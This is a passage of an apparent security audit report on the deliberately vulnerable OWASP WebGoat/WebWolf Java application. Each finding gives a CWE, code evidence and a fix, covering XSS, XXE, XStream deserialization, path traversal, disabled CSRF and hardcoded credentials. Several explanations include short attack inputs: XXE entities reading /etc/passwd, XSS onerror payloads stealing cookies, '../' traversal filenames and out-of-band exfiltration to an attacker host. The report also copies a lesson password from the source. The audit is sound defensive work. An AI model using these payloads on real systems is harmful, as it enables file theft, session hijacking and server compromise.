- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-79
- **Evidence**:
```java
            .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
```
- **Explanation**: The raw SQL exception message (which embeds attacker-controlled input from the injected query) is concatenated into HTML returned to the client. If the output is rendered as HTML, an attacker can inject markup/script through the crafted parameter, producing reflected XSS in the victim's browser. The message should be HTML-escaped or replaced with a generic error.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [HIGH] Insecure Deserialization of Untrusted XML via XStream
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
      XStream xstream = new XStream();
      xstream.setClassLoader(Contact.class.getClassLoader());
      xstream.alias("contact", ContactImpl.class);
      xstream.ignoreUnknownElements();
      ...
        contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The `payload` request parameter is passed directly to `XStream.fromXML()` with no allowlist of permitted types (`xstream.allowTypes(...)` / `addPermission`) and no security framework configured. XStream deserializes arbitrary classes reachable from the class loader, so an attacker can craft XML that instantiates gadget classes (e.g. `java.lang.ProcessBuilder`-style chains, `javax.script`, or any library on the classpath such as commons-collections/commons-beanutils) and achieve remote code execution on the server. The blacklist-style "sanitization" of the payload (stripping `+`, `\r`, `\n`, and normalizing `> ` / ` <`) does not prevent this: it only mangles whitespace/formatting and does not restrict the element names or class types in the XML, so payloads can still be delivered (e.g. via URL-encoded or CDATA-wrapped content). The `catch (Exception ex)` block merely reports the failure message back to the client, additionally leaking internal exception details. This is the exact CVE-2013-7285-style XStream RCE pattern referenced in the code comment.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unescaped `field1` parameter in HTML response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
return success(this)
    .feedback("xss-reflected-5a-success-alert")
    .output(cart.toString())
    .build();
```
- **Explanation**: The `field1` request parameter is concatenated directly into an HTML string that is returned to the browser as the response body with no output encoding/escaping. Any attacker-supplied markup (e.g. `<img src=x onerror=alert(1)>`) is reflected verbatim and executed in the victim's browser context, allowing session/cookie theft or arbitrary actions on behalf of the user. The only guard is a regex (`XSS_PATTERN`) that merely *detects* a specific `<script>alert(...)</script>` payload to grade the assignment — it does not sanitize the output, and it is trivially bypassed with any non-`script` vector (event handlers, `<svg onload>`, `<iframe src=javascript:...>`), so the response is still fully injectable. Note this is the intentionally vulnerable teaching endpoint of the WebGoat XSS lesson; in a production deployment of this code the flaw is a genuine reflected XSS.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
      Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The raw, attacker-controlled request body is handed to an XML parser that permits DTD/external-entity processing (this is the whole point of the "blind" XXE lesson). A POST to `/xxe/blind` with a payload such as:
```xml
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///home/webgoat/.webgoat/XXE/<user>/secret.txt"> ]>
<comment><text>&xxe;</text></comment>
```
causes the parser to resolve the external entity, reading arbitrary local files (or issuing outbound requests to internal hosts via `http://`/`ftp://` SYSTEM identifiers — SSRF). The resolved value is then stored as the comment text and echoed back to the client (`comments.addComment(comment, user, false)`), so the file contents are disclosed directly in the response, and in the "blind" variant can be exfiltrated to an attacker-controlled WebWolf server via an external DTD parameter entity. No entity-expansion/DTD restrictions are applied at this call site.

### [LOW] Assignment success granted when no secret file content is registered (empty-string bypass)
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:71-76`
- **CWE**: CWE-697
- **Evidence**:
```java
    var fileContentsForUser = userToFileContents.getOrDefault(user, "");
    // Solution is posted by the user as a separate comment
    if (commentStr.contains(fileContentsForUser)) {
      return success(this).build();
    }
```
- **Explanation**: If the per-user map has no entry for the authenticated user (e.g. `initialize()` was not run for that user, the map entry was removed, or the user object differs from the one used as the map key), `fileContentsForUser` defaults to the empty string. `String.contains("")` always returns `true`, so any request body — even an empty one — is reported as a successful attack. This lets a user trivially bypass the assignment's success check without performing the XXE, and it also means the "correct answer" comparison is not actually validating knowledge of the secret.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection via unhardened StAX parser
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-82`
- **CWE**: CWE-611
- **Evidence**:
```java
  protected Comment parseXml(String xml, boolean securityEnabled)
      throws XMLStreamException, JAXBException {
    var jc = JAXBContext.newInstance(Comment.class);
    var xif = XMLInputFactory.newInstance();

    // TODO fix me disabled for now.
    if (securityEnabled) {
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
      xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
    }

    var xsr = xif.createXMLStreamReader(new StringReader(xml));

    var unmarshaller = jc.createUnmarshaller();
    return (Comment) unmarshaller.unmarshal(xsr);
  }
```
- **Explanation**: The `XMLInputFactory` is created with default settings, which enable DTD processing and external entity resolution. Setting `ACCESS_EXTERNAL_DTD`/`ACCESS_EXTERNAL_SCHEMA` only restricts *access to* external DTD/schema resources via the JAXP properties; it does **not** disable internal DTD processing or entity expansion, and it is not applied at all when `securityEnabled` is false (the "TODO fix me disabled for now" path). An attacker who can post a comment (e.g. `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><comment><text>&xxe;</text></comment>`) can therefore have the parser resolve external entities, leading to local file disclosure (and, with a `http://` SYSTEM identifier, SSRF from the server). The parser should be hardened with `XMLInputFactory.SUPPORT_DTD = false` and `XMLInputFactory.IS_SUPPORTING_EXTERNAL_ENTITIES = false` (or `IS_REPLACING_ENTITY_REFERENCES = false`), and the JAXB unmarshaller should be given a hardened `XMLStreamReader`/`SAXSource` with an `XMLReader` that has `disallow-doctype-decl` set.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [LOW] Internal stack trace disclosed to client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  String error = ExceptionUtils.getStackTrace(e);
  attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
}
```
- **Explanation**: Any exception raised while parsing the attacker-supplied XML body (including exceptions thrown by the XML parser itself, e.g. malformed entity definitions) is caught and the full stack trace — including internal class names, library versions, file paths and line numbers — is returned verbatim in the HTTP response body. An attacker can deliberately trigger parser errors to fingerprint the server (Jackson/JAXP/Xerces versions, Spring internals), which aids further exploitation such as identifying known-vulnerable parser versions for XXE or other deserialization attacks. The trace should be logged server-side and only a generic error message returned to the client.

Note: the actual XXE sink lives in `CommentsCache.parseXml(...)` (not included in the shown code); the code shown here only forwards the untrusted body to it and, on failure, leaks the resulting stack trace.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) injection via untrusted XML body
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```java
    public AttackResult createNewComment(
        @RequestBody String commentStr, @CurrentUser WebGoatUser user) {
      String error = "";
      try {
        var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts an arbitrary attacker-supplied XML document (`consumes = ALL_VALUE`, raw `@RequestBody String`) and hands it straight to the XML parser with no sanitization, no DOCTYPE/entity rejection, and no `FEATURE_SECURE_PROCESSING`/external-entity disabling applied at this layer. The lesson's own sample DTD (`/xxe/sampledtd`) demonstrates the intended payload: `<!ENTITY % file SYSTEM "file:...">` plus an out-of-band `SYSTEM 'http://...'` entity, i.e. the parser resolves external entities. An attacker can therefore POST a document with an external entity referencing `file:///etc/passwd` (or `http://attacker/`) to read local files or trigger SSRF/out-of-band exfiltration, and the resolved content is echoed back in the comment text (and even in the `failed(...)` output). The `false` flag passed to `parseXml`/`addComment` indicates the "safe" parsing mode is not being used.

### [MEDIUM] Full stack trace disclosure to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```java
      } catch (Exception e) {
        error = ExceptionUtils.getStackTrace(e);
      }
      return failed(this).output(error).build();
```
- **Explanation**: Any parsing exception (including malformed XML and entity-resolution failures) causes the complete server-side stack trace — class/method names, file paths, library versions, and nested cause chains — to be serialized into the HTTP response body. This gives an unauthenticated/low-privilege attacker detailed internal implementation information useful for fingerprinting the stack (e.g. confirming the XML parser and its version, which determines exploitability of the XXE) and for further attacks.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path Traversal in file upload leading to arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: The client-supplied `multipartFile.getOriginalFilename()` is used directly to build the destination path with no sanitization (no stripping of `../`, no rejection of absolute paths, no `getFileName()` normalization). Spring Boot's default `StandardServletMultipartResolver` does not sanitize the filename, so an attacker can submit a multipart part named e.g. `../../../../../../tmp/evil.jsp` (or an absolute path such as `/etc/cron.d/x`) and the file will be written outside the intended per-user upload directory. Because the code first calls `Files.deleteIfExists(destinationFile)`, an attacker can also delete arbitrary existing files. Impact: arbitrary file write/overwrite on the server, potentially remote code execution (e.g. dropping a JSP into a webapp directory) or configuration tampering. Fix: use `Paths.get(multipartFile.getOriginalFilename()).getFileName()` and verify the resolved path's parent equals `destinationDir`.

### [LOW] Internal filesystem path disclosure
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:63`
- **CWE**: CWE-200
- **Evidence**:
```java
@RequestMapping(
    path = "/file-server-location",
    consumes = ALL_VALUE,
    produces = MediaType.TEXT_PLAIN_VALUE)
@ResponseBody
public String getFileLocation() {
  return fileLocation;
}
```
- **Explanation**: This endpoint returns the absolute server-side directory used for storing uploaded files to any caller who can reach the endpoint, disclosing internal filesystem layout and aiding the path-traversal attack above. It should be restricted to authorized users or removed.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Plaintext password storage via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:84-87`
- **CWE**: CWE-256 / CWE-916
- **Evidence**:
```java
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing — passwords are compared and stored in cleartext. Any database dump, backup leak, log, or SQL injection elsewhere in the application immediately yields every user's plaintext credentials, which can be reused for credential-stuffing attacks against other services. A modern adaptive encoder (bcrypt/Argon2/PBKDF2) must be used instead.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```java
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: Disabling CSRF tokens for the whole application means any state-changing endpoint (including authenticated ones such as `/files`, `/requests`, user/profile and file-management operations) can be triggered by a malicious third-party page that an authenticated victim visits. The attacker can cause the victim's browser to submit forged requests with the victim's session cookie, leading to unauthorized file uploads/deletions, request submission, or account actions. CSRF should be enabled (with `CookieCsrfTokenRepository` if JS-based clients need it) rather than turned off.

### [MEDIUM] Unauthenticated access to file upload and request submission endpoints
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37-44`
- **CWE**: CWE-306
- **Evidence**:
```java
                auth.requestMatchers(
                        HttpMethod.GET,
                        "/fileupload/**",
                        "/files/**",
                        "/landing/**",
                        "/PasswordReset/**")
                    .permitAll();
                auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: `POST /files` and `POST /requests` are permitted for anonymous users, and the whole `/fileupload/**` tree is publicly readable. Combined with the disabled CSRF protection, an unauthenticated attacker can upload arbitrary content to the server (potential malware hosting / stored XSS against other users) and enumerate or read uploaded files, and the password-reset flow is exposed without any rate limiting or additional verification at this layer. These endpoints should require authentication (and the reset flow should be hardened with single-use tokens).

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

### [HIGH] Hardcoded default password re-applied on every authentication attempt (authentication bypass)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/user/UserService.java:26`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-287 (Improper Authentication)
- **Evidence**:
```java
  @Override
  public WebWolfUser loadUserByUsername(final String username) throws UsernameNotFoundException {
    WebWolfUser webGoatUser = userRepository.findByUsername(username);
    if (webGoatUser == null) {
      throw new UsernameNotFoundException("User not found");
    }
    webGoatUser.createUser();
    return webGoatUser;
  }
```
- **Explanation**: `loadUserByUsername()` is the Spring Security `UserDetailsService` hook invoked on every login attempt. Before the user object is returned to the authentication provider, `webGoatUser.createUser()` is called, which (in `WebWolfUser`) re-initialises the account with the hard-coded default credential (`"password"`) and default authorities, discarding whatever password was stored by `addUser()`. Consequently the credential actually checked by `DaoAuthenticationProvider` is the well-known default value rather than the secret chosen at registration. Any attacker who registers or knows a target username can authenticate as that user simply by submitting the default password, and the account's real password is silently overwritten on each attempt, so legitimate users are locked out as well. The same call also means the password material used for comparison is not the one the user set, so password-strength/rotation controls are ineffective. Additionally, the password is persisted and compared in clear text (no `PasswordEncoder` is applied in `addUser()`/`loadUserByUsername()`), so any read access to the `UserRepository`/database yields directly usable credentials.

## src/main/resources/application-webgoat.properties

### [MEDIUM] Actuator `env` and `configprops` endpoints exposed, leaking configuration and secrets
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoints.web.exposure.include=env, health, configprops
management.endpoint.health.show-details=always
```
- **Explanation**: Exposing the `env` and `configprops` actuator endpoints publishes the full Spring `Environment` and property sources to any client that can reach them. This includes resolved values of secrets such as `spring.datasource.url` (with DB path), `server.ssl.key-store-password`, `spring.security.oauth2.client.registration.github.client-secret`, and any `WEBGOAT_*` environment variables injected in deployment. Even if Spring Security requires authentication for these paths, the endpoints are still reachable by any authenticated user (WebGoat's user base is self-registered/anonymous in lessons), and `show-details=always` additionally discloses internal DB/connection details via `health`. The safe default is to expose only `health` (and restrict actuator to a separate management port/interface).

### [LOW] Stack traces always included in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: `include-stacktrace=always` returns full exception stack traces (class names, package structure, file paths, and often SQL statements or internal object state) in error responses to unauthenticated clients. This gives attackers detailed implementation insight for further exploitation. It should be `never` in production, or restricted to a `dev` profile.

### [LOW] Hardcoded default keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The bundled PKCS12 keystore (`classpath:goatkeystore.pkcs12`) is protected by the well-known default password `password`. If TLS is enabled (`WEBGOAT_SSLENABLED=true`) without overriding the variable, the private key material is effectively unprotected and the same credential is published via the exposed `env`/`configprops` actuator endpoints. The default should be removed so startup fails unless a password is explicitly supplied.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [MEDIUM] Hardcoded credentials embedded in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The account password is hardcoded in a file served to every browser. Anyone who can fetch the static lesson asset (unauthenticated) obtains the credential and can authenticate as the `Jerry` user directly against `JWT/refresh/login`, bypassing any UI-level controls. Secrets must never be shipped to the client; the login should be performed server-side or the credential removed from the client bundle.

### [LOW] Authentication tokens stored in localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Access and refresh tokens are persisted in `localStorage`, which is readable by any JavaScript running in the page origin. A single XSS flaw anywhere in the application (or a malicious injected script) allows an attacker to exfiltrate both tokens and impersonate the user until expiry. Tokens should be kept in `HttpOnly`, `Secure`, `SameSite` cookies or held in memory only.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] DOM-based XSS via `.html()` injection of server-supplied feedback/output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-182`
- **CWE**: CWE-79
- **Evidence**:
```js
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    this.$curFeedback.show(400)
},

renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
    this.$curOutput.show(400)
},
```
- **Explanation**: The AJAX response body (`data.feedback`, `data.output`) is inserted directly into the DOM with jQuery `.html()`, which parses and executes attacker-supplied HTML/`<script>`/event-handler payloads. The values originate from the lesson endpoints that echo back user-controlled input (WebGoat lessons are explicitly about reflected XSS), so a user submitting `<img src=x onerror=alert(document.cookie)>` in an attack form gets the payload rendered and executed in the victim's own session context. The `removeSlashesFromJSON()` helper (line 164-169) even strips backslashes from the string, further "cleaning" escape sequences and making payloads easier to smuggle past naive filters. The same unsafe pattern exists in `render()` (line 47) where `this.model.get('content')` is injected with `.html()`. Impact: arbitrary JavaScript execution in the application origin, session/cookie theft, and account takeover. Fix: use `.text()` for untrusted content, or sanitize with a strict HTML allow-list before insertion.

### [MEDIUM] Untrusted lesson content injected as raw HTML
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:47`
- **CWE**: CWE-79
- **Evidence**:
```js
this.$el.find('.lesson-content').html(this.model.get('content'));
```
- **Explanation**: The lesson body is written into the DOM as raw HTML. If lesson content is sourced from user-controllable data (e.g., stored lesson/assignment content, or content fetched from a server endpoint that reflects parameters), any embedded script or event handler executes in the page origin. Combined with the `.html()` usage above, this is a persistent/reflected XSS vector. Sanitize or render as text.
